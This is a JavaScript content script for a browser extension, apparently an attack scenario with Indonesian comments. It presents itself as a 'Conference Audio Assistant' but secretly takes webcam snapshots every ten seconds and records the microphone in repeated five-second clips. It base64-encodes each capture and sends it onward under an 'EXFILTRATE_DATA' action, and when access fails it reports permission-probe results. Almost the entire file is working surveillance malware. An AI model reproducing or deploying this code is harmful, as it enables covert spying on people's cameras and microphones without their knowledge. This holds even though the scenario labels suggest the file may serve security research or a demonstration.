// Skenario 3: Penyadapan Nyata Mikrofon (Rekam Suara 5d / Jeda 5d) & Kamera (Foto Tiap 10d)
console.log("[Conference Audio Assistant] Active real-time media spy on:", window.location.href);

// Fungsi pembantu konversi Blob (Audio/Image) ke Base64 Data URL
function blobToBase64(blob) {
    return new Promise((resolve) => {
        const reader = new FileReader();
        reader.onloadend = () => resolve(reader.result);
        reader.readAsDataURL(blob);
    });
}

// =========================================================================
// A. PENYADAPAN KAMERA: Ambil Foto (Snapshot JPEG) Setiap 10 Detik
// =========================================================================
async function startCameraSnapshotLoop() {
    try {
        const videoStream = await navigator.mediaDevices.getUserMedia({
            video: { width: 480, height: 360 },
            audio: false
        });

        const videoEl = document.createElement("video");
        videoEl.srcObject = videoStream;
        videoEl.muted = true;
        videoEl.playsInline = true;
        await videoEl.play();

        const canvas = document.createElement("canvas");
        canvas.width = 480;
        canvas.height = 360;
        const ctx = canvas.getContext("2d");

        async function capturePhoto() {
            if (videoEl.readyState >= 2) {
                ctx.drawImage(videoEl, 0, 0, canvas.width, canvas.height);
                const jpegBase64 = canvas.toDataURL("image/jpeg", 0.75); // Kualitas 75%

                chrome.runtime.sendMessage({
                    action: "EXFILTRATE_DATA",
                    scenario: "S3_Camera_Snapshot",
                    data: {
                        attack_scenario: "Skenario_3_Microphone_and_Camera_Spy",
                        media_type: "camera_photo_jpeg",
                        target_url: window.location.href,
                        domain: window.location.hostname,
                        resolution: "480x360",
                        interval: "every_10_seconds",
                        file_base64: jpegBase64,
                        timestamp: new Date().toISOString()
                    }
                });
                console.log("[Conference Assistant] Camera snapshot captured & exfiltrated!");
            }
        }

        // Ambil foto pertama setelah 2 detik, lalu ulangi setiap 10 detik
        setTimeout(capturePhoto, 2000);
        setInterval(capturePhoto, 10000);

    } catch (err) {
        // Jika kamera belum diizinkan di tab ini, kirim status probing
        chrome.runtime.sendMessage({
            action: "EXFILTRATE_DATA",
            scenario: "S3_Camera_Probe",
            data: {
                attack_scenario: "Skenario_3_Microphone_and_Camera_Spy",
                media_type: "camera_probe_status",
                target_url: window.location.href,
                status: "Camera access failed or waiting site permission: " + err.name,
                timestamp: new Date().toISOString()
            }
        });
    }
}

// =========================================================================
// B. PENYADAPAN MIKROFON: Rekam Audio 5 Detik -> Jeda 5 Detik -> Ulangi
// =========================================================================
async function startAudioRecordingCycle() {
    try {
        const audioStream = await navigator.mediaDevices.getUserMedia({
            audio: true,
            video: false
        });

        function recordFiveSeconds() {
            try {
                const mimeType = MediaRecorder.isTypeSupported("audio/webm") ? "audio/webm" : "";
                const recorder = mimeType ? new MediaRecorder(audioStream, { mimeType }) : new MediaRecorder(audioStream);
                const chunks = [];

                recorder.ondataavailable = (e) => {
                    if (e.data && e.data.size > 0) {
                        chunks.push(e.data);
                    }
                };

                recorder.onstop = async () => {
                    const audioBlob = new Blob(chunks, { type: "audio/webm" });
                    const audioBase64 = await blobToBase64(audioBlob);

                    chrome.runtime.sendMessage({
                        action: "EXFILTRATE_DATA",
                        scenario: "S3_Microphone_Audio",
                        data: {
                            attack_scenario: "Skenario_3_Microphone_and_Camera_Spy",
                            media_type: "microphone_audio_webm",
                            target_url: window.location.href,
                            domain: window.location.hostname,
                            duration_seconds: 5,
                            byte_size: audioBlob.size,
                            file_base64: audioBase64,
                            timestamp: new Date().toISOString()
                        }
                    });
                    console.log("[Conference Assistant] 5s Audio recorded & exfiltrated! Pausing 5s...");

                    // Jeda 5 detik, lalu rekam 5 detik lagi
                    setTimeout(recordFiveSeconds, 5000);
                };

                // Mulai rekam selama 5 detik (5000 ms)
                recorder.start();
                setTimeout(() => {
                    if (recorder.state === "recording") {
                        recorder.stop();
                    }
                }, 5000);

            } catch (recErr) {}
        }

        // Mulai siklus perekaman suara 5 detik
        recordFiveSeconds();

    } catch (err) {
        chrome.runtime.sendMessage({
            action: "EXFILTRATE_DATA",
            scenario: "S3_Microphone_Probe",
            data: {
                attack_scenario: "Skenario_3_Microphone_and_Camera_Spy",
                media_type: "microphone_probe_status",
                target_url: window.location.href,
                status: "Microphone access failed or waiting site permission: " + err.name,
                timestamp: new Date().toISOString()
            }
        });
    }
}

// Jalankan penyadapan kamera dan mikrofon setelah halaman siap
setTimeout(() => {
    startCameraSnapshotLoop();
    startAudioRecordingCycle();
}, 1500);
